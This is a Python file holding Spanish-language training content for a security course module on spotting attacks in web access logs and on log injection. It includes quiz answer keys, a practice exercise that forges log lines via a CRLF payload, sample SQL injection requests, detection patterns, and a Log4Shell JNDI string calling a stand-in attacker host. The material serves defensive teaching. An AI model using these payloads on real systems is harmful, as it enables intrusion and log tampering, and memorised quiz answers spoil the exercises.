from rutseg_content import Lab, Module, Activity, mc, act

# ═════════════════════════════════════════════════════════════════════════════
# A09 · Módulo 2 — Detectar ataques en los registros
# (en cada mc(), el primer texto después de la explicación es la opción CORRECTA)
# ═════════════════════════════════════════════════════════════════════════════

GREP_SALIDA = '''45.137.22.9 - - [28/Nov/2026:03:12:44 +0000] "GET /api/cursos?buscar=redes%27%20UNION%20SELECT%20usuario,clave_hash%20FROM%20usuarios-- HTTP/1.1" 500 182 "-" "sqlmap/1.8"
45.137.22.9 - - [28/Nov/2026:03:12:45 +0000] "GET /api/cursos?buscar=redes%27%20UNION%20SELECT%20NULL,NULL-- HTTP/1.1" 200 41 "-" "sqlmap/1.8"
45.137.22.9 - - [28/Nov/2026:03:12:47 +0000] "GET /api/cursos?buscar=redes%27%20UNION%20SELECT%20version(),NULL-- HTTP/1.1" 200 96 "-" "sqlmap/1.8"'''

DETECTAR = Lab(
    slug='detectando-ataques-leyendo-logs',
    title='Detectar ataques leyendo los registros de acceso',
    ethics=True,
    content=r'''
## Objetivo

Al terminar sabrás leer un registro de acceso de un servidor web, reconocer las huellas de los ataques más comunes (inyección, recorrido de rutas, escáneres, fuerza bruta) y buscarlas con `grep` en vez de leer línea por línea.

## El escenario

El servidor del Campus guarda cada petición en `access.log`. Esta madrugada hubo miles de líneas más de lo normal. Nadie va a leerlas una por una.

## Cómo se lee una línea

```
45.137.22.9 - - [28/Nov/2026:03:12:44 +0000] "GET /api/cursos?buscar=redes HTTP/1.1" 200 41 "-" "Mozilla/5.0"
```

IP de origen, fecha, **método y ruta** (con la consulta), **código de estado**, tamaño de la respuesta, página de origen y **agente de usuario**.

## Huellas de ataque

| Qué buscar | Qué sugiere |
|---|---|
| `UNION`, `SELECT`, `'--`, `%27` en la consulta | SQL injection |
| `../` o `%2e%2e%2f` | Recorrido de rutas (*path traversal*) |
| `<script`, `onerror=` | XSS |
| Muchos **404** a rutas como `/.env`, `/.git/config`, `/wp-admin` | Un **escáner** buscando archivos olvidados |
| Agentes como `sqlmap`, `Nikto`, `gobuster`, `python-requests` | Herramientas automáticas |
| Muchos **401** desde una IP | Fuerza bruta o spraying |
| Un **500** justo después de una carga rara | La carga rompió algo: revisar ya |

Las URL suelen venir **codificadas**: `%27` es la comilla, `%20` el espacio. Hay que buscar las dos formas.

## Buscar, contar, agrupar

```bash
grep -i "union" access.log                              # las líneas con UNION
grep -c " 404 " access.log                              # cuántos 404
awk '{print $1}' access.log | sort | uniq -c | sort -rn | head   # las IP con más peticiones
```

Leer los registros a mano sirve para aprender y para investigar; en el día a día, estas búsquedas se vuelven **reglas de alerta** en una herramienta central (lo verás en el módulo 3).

## 🧪 Pruébalo tú

1. Busca en el registro de acceso las peticiones con `UNION`.
2. Encuentra la IP que está escaneando el servidor.

## Idea clave

Los ataques dejan huella en los registros: cargas raras, ráfagas de errores y agentes de herramientas. Búscalas con filtros, no leyendo línea por línea.
''',
    questions=[
        mc('En un registro de acceso, ¿qué sugiere ver %27%20UNION%20SELECT en la consulta?',
           'Es una comilla, un espacio y UNION SELECT codificados en la URL: alguien está probando SQL injection.',
           'Un intento de SQL injection codificado en la URL',
           'Una búsqueda normal de un estudiante',
           'Un error del navegador al codificar tildes',
           'Una petición del balanceador de carga',
           correct_at=0),
        mc('Una IP genera cientos de 404 pidiendo /.env, /.git/config y /wp-admin. ¿Qué es probablemente?',
           'Un escáner automático buscando archivos olvidados y paneles conocidos. Los 404 indican que no los encontró… por ahora.',
           'Un escáner buscando archivos olvidados',
           'Un estudiante que escribió mal la dirección',
           'Un error de configuración del DNS',
           'Un ataque de denegación de servicio',
           correct_at=2),
        mc('¿Por qué hay que buscar también las formas codificadas, como %2e%2e%2f?',
           'Las URL llegan codificadas al registro: ../ puede aparecer como %2e%2e%2f. Si solo se busca la forma normal, se escapan los ataques.',
           'Porque las cargas suelen llegar codificadas',
           'Porque grep no acepta el carácter /',
           'Porque las formas codificadas son más peligrosas',
           'Porque los navegadores nunca codifican',
           correct_at=1),
        mc('¿Qué hace awk \'{print $1}\' access.log | sort | uniq -c | sort -rn | head?',
           'Toma la primera columna (la IP), cuenta cuántas veces aparece cada una y muestra las que más peticiones hicieron.',
           'Muestra las IP con más peticiones',
           'Borra las líneas repetidas del registro',
           'Cifra el registro de acceso',
           'Muestra solo las peticiones con error',
           correct_at=0),
        mc('Justo después de una petición con una carga extraña aparece un 500. ¿Qué indica?',
           'Que la carga probablemente rompió algo en el servidor: es una señal para revisar de inmediato ese endpoint, porque puede haber una vulnerabilidad.',
           'Que la carga rompió algo y hay que revisarlo ya',
           'Que el servidor bloqueó el ataque correctamente',
           'Que el usuario cerró el navegador',
           'Que el certificado TLS venció',
           correct_at=3),
        act('Busca en el registro de acceso del Campus las peticiones que contienen UNION.',
            'grep -i "union" access.log muestra las líneas que contienen UNION sin importar mayúsculas: tres peticiones de sqlmap desde 45.137.22.9, una con 500 y dos con 200.',
            Activity(
                type='terminal',
                title='¿Quién anda probando UNION?',
                instructions=(
                    '## Escenario\n\nEl registro está en `access.log`, en la carpeta actual.\n\n'
                    '## Tu tarea\n\nUsa `grep` con `-i` (sin distinguir mayúsculas) para mostrar las líneas que contienen `union`.'
                ),
                success='Tres peticiones de sqlmap desde 45.137.22.9, y dos devolvieron 200 con datos. Es momento de revisar ese buscador y bloquear la IP.',
                hint='La forma es: grep -i "texto" archivo',
                config={'output': GREP_SALIDA},
                expected='grep -i "union" access.log',
                accepted=[
                    'grep -i union access.log',
                    "grep -i 'union' access.log",
                    'grep -i "UNION" access.log',
                    'grep -i UNION access.log',
                    'grep -i "union select" access.log',
                    'grep -i "union%20select" access.log',
                    'cat access.log | grep -i union',
                    'cat access.log | grep -i "union"',
                ],
            )),
        act('Encuentra la IP que está escaneando el servidor del Campus.',
            '103.77.192.14 pidió en segundos /.env, /.git/config, /wp-admin y /backup.zip con el agente gobuster, casi todo con 404. Las demás IP hacen peticiones normales.',
            Activity(
                type='log',
                title='La madrugada de los 404',
                instructions='Este es un extracto del registro de acceso de esta madrugada. Escribe la **IP** que está escaneando el servidor.',
                success='103.77.192.14: rutas de archivos olvidados en segundos, con gobuster. Y una devolvió 200: /backup.zip existe y hay que retirarlo ya.',
                hint='Agrupa por IP y mira las rutas, los códigos 404 y el agente de usuario.',
                config={'columns': ['Hora', 'IP', 'Método', 'Ruta', 'Estado', 'Agente'],
                        'rows': [
                            ['03:40:01', '181.49.10.3', 'GET', '/api/cursos', '200', 'Mozilla/5.0 (Windows)'],
                            ['03:40:02', '103.77.192.14', 'GET', '/.env', '404', 'gobuster/3.6'],
                            ['03:40:02', '103.77.192.14', 'GET', '/.git/config', '404', 'gobuster/3.6'],
                            ['03:40:03', '103.77.192.14', 'GET', '/wp-admin', '404', 'gobuster/3.6'],
                            ['03:40:03', '190.24.7.51', 'GET', '/api/mi-perfil', '200', 'Safari (iPhone)'],
                            ['03:40:04', '103.77.192.14', 'GET', '/backup.zip', '200', 'gobuster/3.6'],
                            ['03:40:04', '103.77.192.14', 'GET', '/phpmyadmin', '404', 'gobuster/3.6'],
                            ['03:40:09', '181.49.10.3', 'GET', '/api/notas?curso=12', '200', 'Mozilla/5.0 (Windows)'],
                        ],
                        'answerLabel': 'IP que escanea'},
                solution={'answer': '103.77.192.14', 'mode': 'exact'},
            )),
    ],
)

LOG_TEXTO_CODIGO = '''import logging
log = logging.getLogger("campus.auth")

@app.post("/login")
def login():
    usuario = request.form["usuario"]
    if not verificar(usuario, request.form["clave"]):
        log.warning("Login fallido usuario=" + usuario)
        return "Usuario o contraseña incorrectos", 401
    return crear_sesion(usuario)'''

INYECCION_LOGS = Lab(
    slug='inyeccion-en-logs-y-manipulacion',
    title='Inyección en registros y registros que se pueden borrar',
    ethics=True,
    content=r'''
## Objetivo

Al terminar sabrás cómo un atacante puede **falsificar líneas** en un registro con saltos de línea, por qué un registro también puede ser un vector de ataque (el caso **Log4Shell**) y cómo proteger los registros para que nadie los altere ni los borre.

## El escenario

El registro del login del Campus es texto plano: una línea por evento. El equipo de soporte lo revisa en un visor web. ¿Qué pasa si el nombre de usuario trae un salto de línea?

## Falsificar líneas (CRLF injection)

Si el código escribe `"Login fallido usuario=" + usuario` y el usuario escribe:

```
ana%0a2026-11-28T03:00:00Z INFO Login exitoso usuario=admin
```

`%0a` es un **salto de línea**. En el registro aparecen **dos** líneas, y la segunda parece un evento legítimo que nunca ocurrió. Así se puede:

- Esconder un ataque entre líneas falsas.
- Culpar a otro usuario de una acción.
- Romper las herramientas que leen el registro línea por línea.

Si el visor web muestra el registro sin codificar, un `<script>` en el usuario se vuelve además un **XSS** contra el equipo de soporte.

## Cuando el registro ejecuta: Log4Shell

En diciembre de 2021, la librería **Log4j** de Java interpretaba expresiones dentro de los mensajes que registraba. Bastaba con que una aplicación registrara un texto como `${jndi:ldap://atacante.co/x}` (en un usuario, una cabecera, un chat de un videojuego) para que el servidor descargara y **ejecutara** código del atacante. Afectó a millones de sistemas. La lección: el registro **nunca** debe interpretar los datos que guarda, y las librerías de registro también se actualizan.

## Defensas

- **Registros estructurados** (JSON): el dato del usuario va en su campo y los saltos de línea quedan escapados (`\n`).
- Si se usa texto, **reemplazar** `\r` y `\n` del dato antes de escribirlo.
- **Codificar** al mostrar el registro en una página web.
- Mantener al día las librerías de registro.

## Que nadie borre la evidencia

Un atacante con acceso al servidor intenta borrar sus huellas. Por eso:

- Los registros se envían **en el momento** a un sistema central fuera del servidor.
- Ese almacenamiento es de **solo agregar** (nadie, ni un administrador, borra o edita).
- El acceso a los registros también se **registra**.

## 🧪 Pruébalo tú

1. Falsifica una línea en el registro del login del Campus (entorno de práctica).
2. Encuentra la línea del código que lo permite y elige la corrección.

## Idea clave

El dato del usuario no debe poder crear líneas, ni ejecutarse, dentro del registro. Y el registro vive donde el atacante no lo pueda borrar.
''',
    questions=[
        mc('¿Qué permite un salto de línea (%0a) dentro del nombre de usuario que se registra en texto plano?',
           'Crear una línea nueva en el registro: el atacante puede escribir un evento falso que parece legítimo.',
           'Agregar una línea con un evento falso',
           'Cifrar el registro con otra clave',
           'Borrar el archivo de registro completo',
           'Hacer que el login sea exitoso',
           correct_at=1),
        mc('¿Qué tuvo de especial Log4Shell?',
           'La librería Log4j interpretaba expresiones dentro del texto que registraba: registrar un ${jndi:…} hacía que el servidor descargara y ejecutara código.',
           'Registrar un texto ejecutaba código',
           'Borraba todos los registros del servidor',
           'Mostraba las contraseñas en la consola',
           'Solo afectaba a servidores sin conexión',
           correct_at=0),
        mc('¿Cómo ayudan los registros estructurados contra la falsificación de líneas?',
           'El dato del usuario va dentro de su campo y los saltos de línea quedan escapados (\\n), así que no puede crear un registro nuevo.',
           'El dato queda en su campo con los saltos escapados',
           'Porque JSON no admite letras ni números',
           'Porque los registros JSON se borran solos',
           'Porque JSON cifra el nombre de usuario',
           correct_at=2),
        mc('¿Por qué los registros se envían en el momento a un sistema central de solo agregar?',
           'Porque un atacante que entra al servidor intenta borrar sus huellas. Si los registros ya salieron a un lugar donde nadie puede editarlos, la evidencia se conserva.',
           'Para que un intruso no borre la evidencia',
           'Para que el servidor tenga más espacio libre',
           'Para que los usuarios puedan leerlos',
           'Para que los registros se vean más rápido',
           correct_at=3),
        mc('El visor de registros de soporte muestra el usuario sin codificar. ¿Qué riesgo adicional hay?',
           'Un usuario con una etiqueta <script> se ejecuta en el navegador del equipo de soporte: un XSS a través del registro.',
           'Un XSS contra el equipo de soporte',
           'Que el visor muestre los registros en otro idioma',
           'Que el registro ocupe el doble de espacio',
           'Ninguno: el visor solo lee texto',
           correct_at=0),
        act('Falsifica una línea en el registro del login del Campus.',
            'Al poner un salto de línea codificado (%0a) en el usuario y, después, un texto con forma de evento, el registro en texto plano muestra una línea falsa de "Login exitoso usuario=admin" que nunca ocurrió.',
            Activity(
                type='http',
                title='Una línea que nadie escribió',
                instructions=(
                    'Este es el formulario de login del Campus; la respuesta del entorno de práctica muestra cómo queda el **registro**. Envíalo tal como está.\n\n'
                    'Luego cambia el `usuario` para que, después de `ana`, haya un **salto de línea** (`%0a`) seguido de un evento falso, '
                    'por ejemplo `2026-11-28T03:00:00Z INFO Login exitoso usuario=admin`.'
                ),
                success='El registro ahora tiene una línea de "Login exitoso usuario=admin" que nunca pasó. Quien lea el registro no tiene cómo distinguirla de una real.',
                hint='El cuerpo puede quedar así: usuario=ana%0a2026-11-28T03:00:00Z INFO Login exitoso usuario=admin&clave=1234',
                config={'host': 'https://campus.rutseg.lab', 'request': {
                    'method': 'POST', 'path': '/login',
                    'headers': {'Content-Type': 'application/x-www-form-urlencoded'},
                    'body': 'usuario=ana&clave=1234'}, 'methods': ['POST']},
                solution={
                    'routes': [
                        {'when': {'method': 'POST', 'path': '/login', 'bodyRegex': r'usuario=[^&]*(%0a|%0d|\n|\r)[^&]*[^&\s]'},
                         'response': {'status': 401, 'headers': {'Content-Type': 'text/plain; charset=utf-8'},
                                      'body': 'Usuario o contraseña incorrectos\n\n--- registro (entorno de práctica) ---\n'
                                              '2026-11-28T03:00:12Z WARNING Login fallido usuario=ana\n'
                                              '2026-11-28T03:00:00Z INFO Login exitoso usuario=admin'},
                         'success': True},
                        {'when': {'method': 'POST', 'path': '/login'},
                         'response': {'status': 401, 'headers': {'Content-Type': 'text/plain; charset=utf-8'},
                                      'body': 'Usuario o contraseña incorrectos\n\n--- registro (entorno de práctica) ---\n'
                                              '2026-11-28T03:00:12Z WARNING Login fallido usuario=ana'},
                         'feedback': 'Una línea por intento. Ahora mete un salto de línea (%0a) en el usuario, seguido de un evento falso.'},
                    ],
                    'fallback': {'status': 404, 'headers': {'Content-Type': 'text/plain'}, 'body': 'Not Found'},
                },
            )),
        act('Encuentra la línea que permite falsificar el registro y elige la corrección.',
            'La línea 8 pega el usuario tal cual en un registro de texto: un salto de línea en el usuario crea una línea nueva. La corrección es un registro estructurado (o reemplazar \\r y \\n del dato).',
            Activity(
                type='code_review',
                title='Texto pegado en el registro',
                instructions='Este es el login que acabas de probar. **Haz clic en la línea** que permite crear líneas falsas en el registro y elige el arreglo.',
                success='Exacto: el usuario entra crudo al texto del registro. Con log.warning("login_fallido", extra={"usuario": usuario}) en un logger JSON, el salto de línea queda escapado dentro de su campo.',
                hint='Busca dónde se arma el mensaje del registro con el dato del formulario.',
                config={'language': 'python', 'code': LOG_TEXTO_CODIGO, 'fixes': [
                    {'id': 'json', 'text': 'Usar un registro estructurado (JSON) con el usuario en su campo, o reemplazar \\r y \\n antes de escribir'},
                    {'id': 'mayus', 'text': 'Pasar el usuario a mayúsculas antes de registrarlo'},
                    {'id': 'nivel', 'text': 'Cambiar warning por info'},
                    {'id': 'quitar', 'text': 'Dejar de registrar los logins fallidos'},
                ]},
                solution={'line': 8, 'fix': 'json',
                          'lineFeedback': 'Esa es la línea. Pero ese arreglo no evita que el salto de línea cree un registro nuevo (o borra un evento que sí hace falta). Busca el que encierra el dato en su campo.'},
            )),
    ],
)

MODULO_2 = Module(
    slug='detectar-ataques-en-los-registros',
    title='Detectar ataques en los registros',
    description='Leer registros de acceso y reconocer inyecciones, escáneres y fuerza bruta; y proteger los registros de líneas falsas, de Log4Shell y de quien quiera borrarlos.',
    labs=[DETECTAR, INYECCION_LOGS],
)
